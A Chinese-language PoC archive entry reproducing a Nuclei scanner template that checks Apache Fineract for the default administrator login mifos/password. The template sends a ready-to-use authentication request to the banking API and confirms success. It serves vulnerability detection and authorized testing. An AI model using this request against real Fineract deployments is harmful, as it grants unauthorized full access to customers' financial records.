---
title: 'apache-fineract-default-login: Apache Fineract - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: fineract
published: '2026-11-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-fineract-default-login.yaml
biupoc_url: https://poc.biu.life/ti/oiL_CFW-rPp6XUYqRXH3e3ifWpKaX2_kdlmWqr0VT-MGlVG5k0AL2D3GDc4f1BhnbNukbaAPAJ03DCHml6n1luKTxa2RvaE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-fineract-default-login.yaml
---

# apache-fineract-default-login: Apache Fineract - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oiL_CFW-rPp6XUYqRXH3e3ifWpKaX2_kdlmWqr0VT-MGlVG5k0AL2D3GDc4f1BhnbNukbaAPAJ03DCHml6n1luKTxa2RvaE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：fineract
- **收录日期**：2026-11-16
- **PoC 状态**：Public

## 描述

Apache Fineract ships with the default administrator account mifos/password in the default tenant. An attacker can authenticate to the core banking API with full permissions and read or modify clients, loans, savings accounts and accounting data.

## PoC

```yaml
id: apache-fineract-default-login

info:
  name: Apache Fineract - Default Login
  author: s4e-io
  severity: high
  description: |
    Apache Fineract ships with the default administrator account mifos/password in the default tenant. An attacker can authenticate to the core banking API with full permissions and read or modify clients, loans, savings accounts and accounting data.
  reference:
    - https://github.com/apache/fineract/blob/1.16.1/README.md
    - https://github.com/apache/fineract/blob/1.16.1/fineract-provider/src/main/resources/db/changelog/tenant/parts/0002_initial_data.xml
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:fineract:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    vendor: apache
    product: fineract
  tags: apache,fineract,mifos,default-login,vuln

http:
  - raw:
      - |
        POST /fineract-provider/api/v1/authentication HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        Fineract-Platform-TenantId: default

        {"username":"{{username}}","password":"{{password}}"}

    attack: pitchfork
    payloads:
      username:
        - mifos
      password:
        - password

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "application/json")'
          - 'contains_all(body, "\"authenticated\":true","\"base64EncodedAuthenticationKey\":","\"username\":\"mifos\"")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - username + ":" + password
# digest: 4a0a00473045022100d77e0e2b7064c78b1b157ae305d8c0a40d2da995ce30517b8584e807cc398b1f022017cad16b949b873eef6afa398b42e7c3eb60c60aff1e45dfda524350b98ac486:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_apache-fineract-default-login-apache-fineract-default-login.yaml`](../../pocs/2026/2026_apache-fineract-default-login-apache-fineract-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/apache/apache-fineract-default-login.yaml
